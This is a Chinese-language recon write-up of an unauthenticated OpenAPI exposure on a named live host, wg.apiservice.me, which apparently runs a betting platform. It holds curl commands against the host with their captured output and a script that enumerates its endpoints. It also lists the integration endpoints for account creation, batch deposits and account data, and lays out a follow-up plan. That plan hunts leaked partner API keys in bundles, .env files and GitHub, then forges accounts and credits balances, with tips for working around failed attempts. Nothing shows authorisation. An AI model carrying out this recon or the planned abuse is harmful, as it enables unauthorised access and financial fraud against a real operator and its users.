# WG Platform 对接网关 /api-docs-json 未鉴权暴露 OpenAPI 契约

## 0. 结论一句话
主机对全站业务路径强制 x-api-key，但 `/api-docs-json` 在中间件白名单里：匿名拿 200 + 20986 字节 OpenAPI 3.0.0，得到 13 个 POST 集成端点与 16 个 schema 的完整字段语义。

## 1. 复现（全程零凭证）
```bash
T=https://wg.apiservice.me

# 基线：无头被拒（证明门存在）
curl -sk -o /dev/null -D - "$T/" | head -3
# HTTP/2 403
# {"code":-1,"msg":"Missing x-api-key header. Access denied.","success":false}   # 76B

# 错 key 被拒（证明是 key 校验不是路径校验）
curl -sk -H 'x-api-key: zzq9x7randomkey6427' "$T/"
# 403  67B  {"code":-1,"msg":"Invalid API key. Access denied.","success":false}

# 归一化：/health 同样 403 Missing
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "$T/health"   # 403 76

# 白名单路径：零凭证 200
curl -sk -A "$ARTEX_UA" -o wg_openapi.json -w 'HTTP %{http_code} size=%{size_download}\n' "$T/api-docs-json"
# HTTP 200 size=20986
```

## 2. 判据
- `/api-docs-json` → 200，`content-type: application/json`，正文：
  `{"openapi":"3.0.0","info":{"title":"WG API Documentation","description":"API documentation cho WG Platform","version":"1.0"},"paths":{...}}`
- `paths` 计数 13（全部 POST），`components.schemas` 计数 16。
- 三条负控（/、/health、错 key）全 403 → 结论是"文档白名单放行"，不是"整站无鉴权"。

## 3. 从文档里能直接拿到什么
关键端点（全部 POST，路径与 DTO 原样来自文档）：
- `/register` — 注册会员并返回 `userkey`（用于登录系统的票据）。DTO 含 `safeCode`、`inviter_code` 等字段。
- `/deposit/batch` — 批量手工充值 / 给玩家批量加点（金额与目标账号字段齐全）。
- `/deposit/orders`、`/withdraw/orders` — 充值/提现订单查询。
- `/user/list`、`/user/account-detail` — 会员列表与账户明细。
- `/bet-records/details` 等 `/bet-records/*` — 注单明细。
- `/agent/check` — 代理校验。

意义：这批端点本身就是"造号 + 加点 + 查账"的成套能力，一旦 x-api-key 被拿到/绕过，最短路径是 `/register` 造号 → `/deposit/batch` 加点 → `/withdraw/orders` 或 `/user/account-detail` 取证据。文档给出的字段名（含内部校验字段）就是盲打字典。

## 4. 枚举脚本
```bash
python3 - <<'PY'
import json
d = json.load(open('wg_openapi.json'))
print('openapi', d['openapi'], '| title', d['info']['title'])
for p, v in d['paths'].items():
    for m, op in v.items():
        print(m.upper(), p, '|', op.get('summary','')[:60])
print('schemas:', ', '.join(d['components']['schemas']))
PY
```

## 5. 主机同族对照（判定该文档面独有）
同族主机 `cs / hf / mark / sm / call`.apiservice.me 的 `/api-docs-json` 全部返回 404 NestJS 信封：
```json
{"message":"Cannot GET /api-docs-json","error":"Not Found","statusCode":404}
```
说明只有 wg 主机挂了这套对接文档。

## 6. 文档内是否含真实密钥
95 处 `example` 全为占位值（`USER123` / `SAFECODE123` / `123aaabc`），不含真实 apiKey。所以本条的价值是接口契约，不是凭据泄露。

## 7. 后续利用方向（本条只到 recon 为止）
1. 用文档里的路径 + 字段名对 `/register`、`/deposit/batch` 做**有 key / 无 key** 两态盲打，确认 x-api-key 是否为唯一门。
2. 若在其他资产（前端 bundle、合作方站点、.env、GitHub）里拿到伙伴 apiKey，直接按 DTO 组装请求验证最小写操作（造一个号或给自建号加最小分值作为证据）。
3. 文档站本身若同时暴露 `/swagger`、`/api-docs`、`/redoc`，一并收（NestJS 常见多挂载点）。

## 8. 失败时的常见原因
- 本机系统代理改写了 Host/SNI → 加 `--noproxy '*'` 或 `curl --resolve`。
- 只看到 403 就放弃 → 必须做 `/` 和错 key 两条负控，分清 Missing / Invalid 分支。
- 用同族其他主机试 → 404，文档只挂在 wg 主机。
- 只试 `/api-docs-json` → 补试 `/api-docs`、`/swagger`、`/swagger-json`、`/docs-json`、`/api-json`。
- 证书链不全 → `-k`。